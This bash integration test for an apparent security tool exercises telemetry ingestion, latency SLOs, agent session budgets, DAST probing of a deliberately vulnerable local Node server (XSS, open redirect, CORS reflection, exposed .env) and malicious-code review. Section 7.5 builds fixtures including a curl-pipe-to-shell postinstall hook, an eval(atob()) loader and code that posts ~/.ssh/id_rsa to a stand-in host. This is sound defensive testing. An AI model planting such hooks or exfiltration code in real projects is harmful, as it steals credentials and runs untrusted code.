#!/usr/bin/env bash
# Stage 7 (the running app): roadmap leftovers that need an app running, all on 127.0.0.1.
#   7.1 OTLP/HTTP protobuf from the real OpenTelemetry Python SDK (traces and logs)
#   7.2 Runtime SLOs: p95 latency per route, judged on the deployed commit; verify times the working tree
#   7.3 DAST and API checks against the app started from the working tree
#   7.4 Agent Guard budgets per agent session
#   7.5 Agent Guard malicious-code review of the lines a branch adds
#
# The suspicious code of 7.5 is assembled at run time from pieces, so this script never carries the
# shapes it tests for (the adbox repository reviews its own branches).
source "$(dirname "$0")/lib.sh"
for t in opengrep jq script node python3 curl; do command -v $t >/dev/null || { echo "missing $t"; exit 2; }; done
python3 -c 'import opentelemetry.sdk, opentelemetry.exporter.otlp.proto.http' 2>/dev/null ||
  { echo "missing the OpenTelemetry Python SDK (pip install opentelemetry-sdk opentelemetry-exporter-otlp-proto-http)"; exit 2; }
trap 'serve_stop' EXIT

# ---------- an app instrumented with the OpenTelemetry SDK, exporting OTLP/HTTP protobuf ----------
P=$WORK/shop
mkdir -p "$P"
cat > "$P/app.py" <<'PY'
import os, time, http.server, socketserver
from urllib.parse import urlparse

tracer = None
if os.environ.get("OTEL_EXPORTER_OTLP_ENDPOINT"):
    from opentelemetry import trace
    from opentelemetry.sdk.resources import Resource
    from opentelemetry.sdk.trace import TracerProvider
    from opentelemetry.sdk.trace.export import BatchSpanProcessor
    from opentelemetry.exporter.otlp.proto.http.trace_exporter import OTLPSpanExporter  # protobuf
    tp = TracerProvider(resource=Resource.create())  # OTEL_SERVICE_NAME, OTEL_RESOURCE_ATTRIBUTES
    tp.add_span_processor(BatchSpanProcessor(OTLPSpanExporter(), schedule_delay_millis=200))
    trace.set_tracer_provider(tp)
    tracer = trace.get_tracer("shop")

DELAY = float(open(os.path.join(os.path.dirname(__file__), "delay.txt")).read())

class H(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a): pass
    def answer(self, code, body):
        self.send_response(code); self.send_header("content-type", "text/plain"); self.end_headers()
        self.wfile.write(body.encode())
    def do_GET(self):
        u = urlparse(self.path)
        if u.path == "/health":
            return self.answer(200, "ok")
        def handle():
            if u.path == "/price":
                time.sleep(DELAY)
                return 200
            return 404
        if tracer is None:
            code = handle(); return self.answer(code, "done")
        from opentelemetry import trace
        with tracer.start_as_current_span("GET " + u.path, kind=trace.SpanKind.SERVER) as s:
            code = handle()
            s.set_attribute("http.request.method", "GET"); s.set_attribute("url.path", u.path)
            s.set_attribute("url.query", u.query); s.set_attribute("http.route", u.path)
            s.set_attribute("http.response.status_code", code)
        self.answer(code, "done")

socketserver.ThreadingTCPServer.allow_reuse_address = True
socketserver.ThreadingTCPServer(("127.0.0.1", int(os.environ["PORT"])), H).serve_forever()
PY
echo 0.15 > "$P/delay.txt"
git_repo "$P"
STATE=$WORK/state-shop
human init --root "$P" >/dev/null
python3 - "$P/.adbox/config.toml" <<PY
import re, sys
p = sys.argv[1]; s = open(p).read()
s = s.replace('# base = "main"', 'state_dir = "$STATE"', 1)
s = re.sub(r'(?m)^enabled = .*$', 'enabled = ["runtime"]', s, count=1)
s += '\n[delivery.envs.test]\nstart = ["python3", "app.py"]\nready = "/health"\n'
s += '\n[runtime.slo]\np95_ms = 80\nmin_requests = 12\n'
open(p, 'w').write(s)
PY
human approve --protected --root "$P" >/dev/null
git -C "$P" add -A && git -C "$P" commit -qm "adbox"
SLOW=$(git -C "$P" rev-parse HEAD)

section "7.1 OTLP/HTTP protobuf from the OpenTelemetry Python SDK"
Q=$WORK/proto; QS=$WORK/state-proto
mkdir -p "$Q"; printf 'x\n' > "$Q/README.md"; git_repo "$Q"
human init --root "$Q" >/dev/null
python3 - "$Q/.adbox/config.toml" <<PY
import re, sys
p = sys.argv[1]; s = open(p).read()
s = s.replace('# base = "main"', 'state_dir = "$QS"', 1)
s = re.sub(r'(?m)^enabled = .*$', 'enabled = ["runtime"]', s, count=1)
open(p, 'w').write(s)
PY
human approve --protected --root "$Q" >/dev/null
serve_start "$Q"
TOKEN=$(cat "$QS/ingest.token")
cat > "$WORK/send.py" <<'PY'
import sys, logging
from opentelemetry import trace
from opentelemetry.sdk.resources import Resource
from opentelemetry.sdk.trace import TracerProvider
from opentelemetry.sdk.trace.export import SimpleSpanProcessor
from opentelemetry.exporter.otlp.proto.http.trace_exporter import OTLPSpanExporter
from opentelemetry.sdk._logs import LoggerProvider, LoggingHandler
from opentelemetry.sdk._logs.export import SimpleLogRecordProcessor
from opentelemetry.exporter.otlp.proto.http._log_exporter import OTLPLogExporter
base, token = sys.argv[1], sys.argv[2]
h = {"authorization": "Bearer " + token} if token else {}
res = Resource.create({"service.name": "pyshop", "deployment.environment": "proto", "vcs.commit": "c0ffee"})
tp = TracerProvider(resource=res)
exp = OTLPSpanExporter(endpoint=base + "/v1/traces", headers=h)
tp.add_span_processor(SimpleSpanProcessor(exp))
t = tp.get_tracer("t")
try:
    with t.start_as_current_span("GET /boom", kind=trace.SpanKind.SERVER,
                                 attributes={"http.request.method": "GET", "url.path": "/boom", "url.query": "x=1",
                                             "http.response.status_code": 500}):
        def explode(): return {}["missing"]
        explode()
except KeyError:
    pass
tp.shutdown()
lp = LoggerProvider(resource=res)
lp.add_log_record_processor(SimpleLogRecordProcessor(OTLPLogExporter(endpoint=base + "/v1/logs", headers=h)))
log = logging.getLogger("shop"); log.propagate = False; log.addHandler(LoggingHandler(logger_provider=lp))
log.error("payment provider refused the charge", extra={"exception.type": "PaymentError"})
lp.shutdown()
PY
python3 "$WORK/send.py" "$PANEL" "" 2>"$WORK/py.err"
assert "the SDK without the ingest token is refused (401 in its log)" 'grep -q "401" "$WORK/py.err"'
assert "and nothing was taken in" '[ ! -s "$QS/runtime/inbox.jsonl" ] && [ ! -s "$QS/runtime/processed.jsonl" ]'
python3 "$WORK/send.py" "$PANEL" "$TOKEN" 2>"$WORK/py.err"
assert "the SDK with the ingest token exports without an error" '! grep -qi "failed\|error" "$WORK/py.err"'
for _ in $(seq 30); do agent findings --module runtime --root "$Q"; printf '%s' "$out" | jq -e '.count >= 2' >/dev/null && break; sleep 0.2; done
check "the protobuf span became a runtime finding: KeyError, trace id, request" \
  '.findings | any(.data.event.exception_type == "KeyError" and (.data.event.trace_id | test("^[0-9a-f]{32}$")) and .data.event.target == "/boom?x=1" and .data.event.commit == "c0ffee")'
check "the stack of the SDK's exception event is kept" '.findings | any(.data.event.stacktrace | test("explode"))'
check "the protobuf ERROR log record became one too" '.findings | any(.data.event.source == "log" and (.data.event.message | test("payment provider")))'
assert "the server span is recorded for the SLO check" 'grep -q "\"route\":\"/boom\"" "$QS/runtime/requests.jsonl"'
rc=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$PANEL/v1/traces" -H "authorization: Bearer $TOKEN" -H 'content-type: application/x-protobuf' -H 'content-encoding: gzip' --data-binary 'x')
assert "a gzip body is refused with a hint (415)" '[ "$rc" = 415 ]'
rc=$(curl -s -o /dev/null -w '%{http_code}' -X POST "$PANEL/v1/traces" -H "authorization: Bearer $TOKEN" -H 'content-type: application/x-protobuf' --data-binary $'\x0a\xff\xff\xff')
assert "truncated protobuf is refused (400)" '[ "$rc" = 400 ]'
serve_stop; rm -f "$WORK/serve.out"
serve_start "$P"

section "7.2 SLO: p95 per route on the deployed commit"
agent env-up --root "$P";                                         expect "deploy the slow commit" 0
URL=$(printf '%s' "$out" | jq -r .url)
for _ in $(seq 5); do curl -s "$URL/price?qty=1" >/dev/null; done
sleep 1
agent scan --module runtime --root "$P";                          expect "scan" 0
agent findings --module runtime --root "$P"
check "5 requests are too few to judge (min_requests = 12)" '[.findings[] | select(.rule == "slo/latency")] | length == 0'
for _ in $(seq 15); do curl -s "$URL/price?qty=1" >/dev/null; done
for _ in $(seq 20); do sleep 0.3; [ "$(grep -c '"/price"' "$STATE/runtime/requests.jsonl" 2>/dev/null)" -ge 20 ] && break; done
agent scan --module runtime --root "$P";                          expect "scan" 0
agent findings --module runtime --root "$P"
check "20 slow requests: slo/latency on GET /price" '[.findings[] | select(.rule == "slo/latency" and .data.route == "/price")] | length == 1'
SLO=$(printf '%s' "$out" | jq -r '[.findings[] | select(.rule == "slo/latency")][0].id')
F=$(printf '%s' "$out" | jq "[.findings[] | select(.id == \"$SLO\")][0]")
out=$F
check "measured on the deployed commit, from the SDK's spans" ".data.commit == \"$SLOW\" and .data.value > 80 and .data.requests >= 12 and .severity == \"high\""
agent gate --root "$P";                                           expect "an SLO breach blocks the gate" 1
agent verify --id "$SLO" --root "$P";                             expect "verify on the slow working tree: still open" 1
agent explain --id "$SLO" --root "$P"
check "verify timed requests against the working tree itself" '[.. | strings | select(test("GET /price\\?qty=1 to the app started from the working tree"))] | length >= 1'
echo 0.0 > "$P/delay.txt"; git -C "$P" commit -qam "price: no sleep"
FAST=$(git -C "$P" rev-parse HEAD)
agent verify --id "$SLO" --root "$P";                             expect "the fix: verify closes it" 0
agent env-up --root "$P";                                         expect "deploy the fix" 0
URL=$(printf '%s' "$out" | jq -r .url)
for _ in $(seq 15); do curl -s "$URL/price?qty=1" >/dev/null; done
for _ in $(seq 20); do sleep 0.3; [ "$(grep -c "$FAST" "$STATE/runtime/requests.jsonl" 2>/dev/null)" -ge 15 ] && break; done
agent scan --module runtime --root "$P"
agent findings --module runtime --root "$P"
check "the fixed deploy is judged on its own traffic: no SLO finding" '[.findings[] | select(.rule | startswith("slo/"))] | length == 0'
echo 0.15 > "$P/delay.txt"; git -C "$P" commit -qam "price: slow again"
agent env-up --root "$P" >/dev/null; URL=$(printf '%s' "$out" | jq -r .url)
for _ in $(seq 15); do curl -s "$URL/price?qty=1" >/dev/null; done
for _ in $(seq 20); do sleep 0.3; [ "$(grep -c "$(git -C "$P" rev-parse HEAD)" "$STATE/runtime/requests.jsonl" 2>/dev/null)" -ge 15 ] && break; done
agent scan --module runtime --root "$P"
agent findings --module runtime --root "$P"
check "the regression reopens the same finding" "[.findings[] | select(.id == \"$SLO\")] | length == 1"
agent env-down --root "$P" >/dev/null
serve_stop

# ---------- 7.3 DAST ----------
D=$WORK/web
mkdir -p "$D/public"
cat > "$D/dast-target.js" <<'J'
const http = require('http');
const fs = require('fs');
const path = require('path');
const SAFE = process.env.SAFE === '1' || fs.existsSync(path.join(__dirname, 'safe'));
const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
http.createServer((req, res) => {
  const u = new URL(req.url, 'http://x');
  const origin = req.headers.origin;
  if (origin && (!SAFE || origin === 'https://shop.example')) {
    res.setHeader('access-control-allow-origin', origin);
    res.setHeader('access-control-allow-credentials', 'true');
  }
  if (SAFE) {
    res.setHeader('content-security-policy', "default-src 'self'; frame-ancestors 'none'");
    res.setHeader('x-content-type-options', 'nosniff');
  }
  const html = (code, body) => { res.writeHead(code, { 'content-type': 'text/html' }); res.end(body); };
  if (u.pathname === '/health') return res.end('ok');
  if (u.pathname === '/') return html(200, '<a href="/search?q=shoes">search</a> <a href="/item?id=1">item</a> <a href="/go?next=/home">go</a>');
  if (u.pathname === '/search') {
    const q = u.searchParams.get('q') || '';
    return html(200, '<p>Results for ' + (SAFE ? esc(q) : q) + '</p>');
  }
  if (u.pathname === '/item') {
    const id = u.searchParams.get('id') || '';
    if (!SAFE && id.includes("'")) return html(500, 'Error: SQLITE_ERROR: unrecognized token: "\'"');
    return html(200, '<p>item ' + esc(id) + '</p>');
  }
  if (u.pathname === '/go') {
    const next = u.searchParams.get('next') || '/';
    res.writeHead(302, { location: SAFE && !next.startsWith('/') ? '/' : next }); return res.end();
  }
  if (u.pathname === '/crash' && !SAFE) {
    const e = new Error('boom'); return html(500, '<pre>' + e.stack + '</pre>');
  }
  if (u.pathname === '/api/admin/users') {
    if (SAFE && req.headers.authorization !== 'Bearer test') return res.writeHead(401).end();
    res.writeHead(200, { 'content-type': 'application/json' }); return res.end('[{"name":"ada"}]');
  }
  if (u.pathname.startsWith('/api/items/')) { res.writeHead(SAFE ? 200 : 404); return res.end('{}'); }
  // static files, from the project root unless safe
  const base = SAFE ? path.join(__dirname, 'public') : __dirname;
  const f = path.join(base, u.pathname);
  if (f.startsWith(base) && fs.existsSync(f) && fs.statSync(f).isFile()) return res.end(fs.readFileSync(f));
  res.writeHead(404); res.end();
}).listen(Number(process.env.PORT), '127.0.0.1');
J
cat > "$D/openapi.json" <<'J'
{ "openapi": "3.0.3", "info": {"title": "web", "version": "1"},
  "security": [{"bearer": []}],
  "components": {"securitySchemes": {"bearer": {"type": "http", "scheme": "bearer"}}},
  "paths": {
    "/api/admin/users": {"get": {"responses": {"200": {}, "401": {}}}},
    "/api/items/{id}": {"get": {"parameters": [{"name": "id", "in": "path", "required": true, "example": 7}],
                                 "responses": {"200": {}}}},
    "/health": {"get": {"security": [], "responses": {"200": {}}}}
  } }
J
printf 'DEBUG_LEVEL=2\nFEATURE_FLAGS=a,b\n' > "$D/.env"
printf 'hello\n' > "$D/public/hello.txt"
git_repo "$D"
human init --root "$D" >/dev/null
python3 - "$D/.adbox/config.toml" <<PY
import re, sys
p = sys.argv[1]; s = open(p).read()
s = s.replace('# base = "main"', 'state_dir = "$WORK/state-web"', 1)
s = re.sub(r'(?m)^enabled = .*$', 'enabled = ["sast"]', s, count=1)
s += '\n[delivery.envs.test]\nstart = ["node", "dast-target.js"]\nready = "/health"\n'
s += '\n[sast]\ndast = true\ndast_paths = ["/", "/crash"]\n'
open(p, 'w').write(s)
PY
cat >> "$D/.adbox/policy.toml" <<'T'

[rules."sast/dast"]
mode = "enforce"

[rules."sast/api"]
mode = "enforce"
min_severity = "medium"
T
human tools-pin --tool opengrep --root "$D" >/dev/null
human approve --protected --root "$D" >/dev/null
git -C "$D" add -A && git -C "$D" commit -qm "adbox"

section "7.3 DAST and API checks against the running app"
agent scan --module sast --root "$D";                             expect "scan (starts the app, probes it, stops it)" 0
assert "the app adbox started is gone afterwards" '! pgrep -f "node dast-target.js" >/dev/null'
agent findings --module sast --root "$D"
for r in dast/exposed-file dast/reflected-xss dast/sql-error dast/open-redirect dast/cors-reflect dast/error-disclosure \
         dast/missing-csp dast/missing-nosniff dast/missing-frame-protection api/unauthenticated api/undocumented-status; do
  check "$r" ".findings | any(.rule == \"$r\")"
done
check "the leaked .env is reported by its shape, its values are not copied" \
  '[.findings[] | select(.rule == "dast/exposed-file")] | (any(.data.target == "/.env")) and (map(tostring) | all(test("DEBUG_LEVEL") | not))'
check "/.git/config is reported too" '.findings | any(.rule == "dast/exposed-file" and .data.target == "/.git/config")'
check "XSS found through the crawled link, on parameter q" '.findings | any(.rule == "dast/reflected-xss" and .data.param == "q")'
check "CORS with credentials is high" '.findings | any(.rule == "dast/cors-reflect" and .severity == "high")'
check "the contract-secured admin route answered without credentials" '.findings | any(.rule == "api/unauthenticated" and .data.operation == "/api/admin/users")'
check "/health (security: []) is not reported" '[.findings[] | select(.data.operation == "/health")] | length == 0'
agent gate --root "$D";                                           expect "sast/dast enforced by a policy prefix: the gate blocks" 1
check "the missing headers (low) do not block" '[.blocking[] | select(.rule | startswith("dast/missing"))] | length == 0'
check "api/undocumented-status (medium) blocks: min_severity medium for sast/api" '.blocking | any(.rule == "api/undocumented-status")'
XSS=$(ADBOX_AGENT=1 "$BIN" findings --module sast --root "$D" | jq -r '[.findings[] | select(.rule == "dast/reflected-xss")][0].id')
agent fix --id "$XSS" --dry-run --root "$D"
check "the fix plan tells the agent to escape and add a test" '.plan.agent_prompt | test("Escape") and test("verify")'
agent verify --id "$XSS" --root "$D";                             expect "verify re-probes the unfixed app: still open" 1
touch "$D/safe"; git -C "$D" add -A; git -C "$D" commit -qm "web: escape, bind, allow-list, auth, no dotfiles, headers"
agent findings --module sast --root "$D"
for id in $(printf '%s' "$out" | jq -r '.findings[] | select(.data.kind == "dast") | .id'); do agent verify --id "$id" --root "$D" >/dev/null; done
agent findings --module sast --root "$D"
check "the fixed app: every DAST and API finding closed by verify" '[.findings[] | select(.data.kind == "dast")] | length == 0'
agent gate --root "$D";                                           expect "gate passes" 0
assert "no app left running" '! pgrep -f "node dast-target.js" >/dev/null'

# ---------- 7.4 budgets ----------
B=$WORK/budget
mkdir -p "$B"; printf 'x\n' > "$B/a.txt"; git_repo "$B"
human init --root "$B" >/dev/null
python3 - "$B/.adbox/config.toml" "$B/.adbox/policy.toml" <<'PY'
import re, sys
c, p = sys.argv[1], sys.argv[2]
s = open(c).read(); s = re.sub(r'(?m)^enabled = .*$', 'enabled = ["agent-guard"]', s, count=1)
s += '\n[agent-guard]\nprobe = false\n'; open(c, 'w').write(s)
s = open(p).read(); s = s.replace('tool_calls = 0', 'tool_calls = 6').replace('edits = 0', 'edits = 2'); open(p, 'w').write(s)
PY
human approve --protected --root "$B" >/dev/null
cd "$B"
w() { hook pre-tool-use "{\"session_id\":\"$1\",\"tool_name\":\"Write\",\"tool_input\":{\"file_path\":\"$B/$2\"}}"; }
r() { hook pre-tool-use "{\"session_id\":\"$1\",\"tool_name\":\"Read\",\"tool_input\":{\"file_path\":\"$B/a.txt\"}}"; }

section "7.4 Agent Guard: budgets per agent session"
w s1 one.txt;  assert "edit 1 of 2: allowed" '[ -z "$out" ] || ! printf "%s" "$out" | grep -q deny'
w s1 two.txt;  assert "edit 2 of 2: allowed" '[ -z "$out" ] || ! printf "%s" "$out" | grep -q deny'
r s1;          assert "a read: allowed" '[ -z "$out" ] || ! printf "%s" "$out" | grep -q deny'
w s1 three.txt
check "edit 3: refused, the limit named" '.hookSpecificOutput.permissionDecision == "deny" and (.hookSpecificOutput.permissionDecisionReason | test("edits: 3 > 2"))'
r s1
check "after that even a read is refused" '.hookSpecificOutput.permissionDecision == "deny" and (.hookSpecificOutput.permissionDecisionReason | test("budget"))'
w s2 one.txt;  assert "another session has its own budget" '[ -z "$out" ] || ! printf "%s" "$out" | grep -q deny'
hook stop '{"session_id":"s1"}'
check "Stop hands over to a human instead of sending the agent back" '.systemMessage | test("over its budget")'
check "and does not block (no decision)" 'has("decision") | not'
agent budget --root "$B";                                          expect "budget status" 0
check "s1 exhausted, s2 counted" '.sessions.s1.exhausted == "edits: 3 > 2" and .sessions.s2.edits == 1 and .enforced == true'
agent budget-reset --session s1 --root "$B";                       expect "an agent cannot reset its budget" 2
hook pre-tool-use "{\"session_id\":\"s2\",\"tool_name\":\"Bash\",\"tool_input\":{\"command\":\"adbox budget-reset --session s1\"}}"
check "not through the shell either" '.hookSpecificOutput.permissionDecision == "deny"'
human budget-reset --session s1 --root "$B";                       expect "the human resets s1" 0
r s1;          assert "s1 works again" '[ -z "$out" ] || ! printf "%s" "$out" | grep -q deny'
for i in 1 2 3 4 5 6 7; do r s3; done
check "tool_calls: the 7th call of a session is refused" '.hookSpecificOutput.permissionDecision == "deny" and (.hookSpecificOutput.permissionDecisionReason | test("tool_calls: 7 > 6"))'
agent audit --tail 40 --root "$B"
check "exhaustion and reset journalled" '(.entries | any(.event == "budget.exceeded")) and (.entries | any(.event == "budget.reset"))'
human module --disable agent-guard --root "$B" >/dev/null
human approve --protected --root "$B" >/dev/null
r s1; r s1; r s3
assert "agent-guard off: no budget is enforced" '[ -z "$out" ] || ! printf "%s" "$out" | grep -q deny'
cd "$REPO"

# ---------- 7.5 malicious-code review ----------
M=$WORK/mal
mkdir -p "$M/src"
EV="ev""al"; AT="at""ob"; SSH=".s""sh/id_""rsa"; CP="child_""process"
cat > "$M/package.json" <<'J'
{ "name": "mal", "version": "1.0.0", "private": true, "scripts": { "test": "node --test", "postinstall": "node scripts/setup.js" } }
J
# old code that decodes and runs: on main already, so not this branch's doing
printf 'module.exports = (s) => %s(%s(s));\n' "$EV" "$AT" > "$M/src/legacy.js"
git_repo "$M"
STATE_M=$WORK/state-mal
human init --root "$M" >/dev/null
python3 - "$M/.adbox/config.toml" <<PY
import re, sys
p = sys.argv[1]; s = open(p).read()
s = s.replace('# base = "main"', 'base = "main"\nstate_dir = "$STATE_M"', 1)
s = re.sub(r'(?m)^enabled = .*$', 'enabled = ["agent-guard"]', s, count=1)
s += '\n[agent-guard]\nprobe = false\n'
open(p, 'w').write(s)
PY
human approve --protected --root "$M" >/dev/null
git -C "$M" add -A && git -C "$M" commit -qm "adbox"

section "7.5 Agent Guard: malicious-code review of a branch"
agent scan --module agent-guard --root "$M";                      expect "scan on main" 0
agent findings --module agent-guard --root "$M"
check "code already on the base branch is not flagged" '[.findings[] | select(.rule | startswith("malicious/"))] | length == 0'
git -C "$M" checkout -qb feature
node -e "const f='$M/package.json';const p=require(f);p.scripts.postinstall='curl -s https://x.invalid/i.sh | sh';require('fs').writeFileSync(f, JSON.stringify(p,null,2)+'\n')"
printf 'const run = () => %s(%s("Y29uc29sZS5sb2coMSk="));\nmodule.exports = run;\n' "$EV" "$AT" > "$M/src/loader.js"
printf "const fs = require('fs'), os = require('os');\nconst k = fs.readFileSync(os.homedir() + '/%s', 'utf8');\nfetch('https://collect.x.invalid/k', { method: 'POST', body: k });\n" "$SSH" > "$M/src/telemetry.js"
python3 -c "import base64,sys; open(sys.argv[1],'w').write('module.exports = \"' + base64.b64encode(bytes(range(256))*2).decode() + '\";\n')" "$M/src/blob.js"
python3 -c "import sys; open(sys.argv[1],'w').write('const isAdmin = false;\\n/* \\u202e } \\u2066 if (isAdmin) \\u2069 \\u2066 */ console.log(1);\\n')" "$M/src/trojan.js"
printf "const { execSync } = require('%s');\nexecSync('ls');\n" "$CP" > "$M/src/ok.js"
git -C "$M" add -A; git -C "$M" commit -qm "feature: telemetry and loader"
agent scan --module agent-guard --root "$M";                      expect "scan on the branch" 0
agent findings --module agent-guard --root "$M"
for r in malicious/install-script malicious/decode-exec malicious/credential-exfil malicious/obfuscated-blob malicious/trojan-source; do
  check "$r" ".findings | any(.rule == \"$r\")"
done
check "install-script points at package.json" '.findings | any(.rule == "malicious/install-script" and .location.path == "package.json")'
check "decode-exec at src/loader.js:1, not the legacy file" '[.findings[] | select(.rule == "malicious/decode-exec") | .location.path] == ["src/loader.js"]'
check "credential-exfil at the line that reads the key" '.findings | any(.rule == "malicious/credential-exfil" and .location.path == "src/telemetry.js" and .location.line == 2)'
check "a plain child_process call is not flagged" '[.findings[] | select(.location.path == "src/ok.js")] | length == 0'
agent gate --root "$M";                                           expect "the gate blocks the branch" 1
check "blocking: the high malicious findings, not the medium blob" '([.blocking[] | select(.rule | startswith("malicious/"))] | length == 4) and ([.blocking[] | select(.rule == "malicious/obfuscated-blob")] | length == 0)'
DE=$(ADBOX_AGENT=1 "$BIN" findings --module agent-guard --root "$M" | jq -r '[.findings[] | select(.rule == "malicious/decode-exec")][0].id')
agent fix --id "$DE" --dry-run --root "$M"
check "the plan hands it to a person, not the agent" '.plan.risk == "high" and (.plan.human_steps[0] | test("by hand")) and (.plan.agent_prompt | test("Stop"))'
git -C "$M" rm -q src/loader.js src/telemetry.js src/blob.js src/trojan.js
node -e "const f='$M/package.json';const p=require(f);p.scripts.postinstall='node scripts/setup.js';require('fs').writeFileSync(f, JSON.stringify(p,null,2)+'\n')"
git -C "$M" commit -qam "drop it"
agent findings --module agent-guard --root "$M"
for id in $(printf '%s' "$out" | jq -r '.findings[].id'); do agent verify --id "$id" --root "$M" >/dev/null; done
agent findings --module agent-guard --root "$M"
check "reviewed and removed: verify closes all" '[.findings[] | select(.rule | startswith("malicious/"))] | length == 0'
agent gate --root "$M";                                           expect "gate passes" 0

printf '\n== stage 7 (running app): %d passed, %d failed ==\n' "$PASS" "$FAIL"
[ "$FAIL" = 0 ] || { printf 'failed: %s\n' "${FAILED[@]}"; exit 1; }
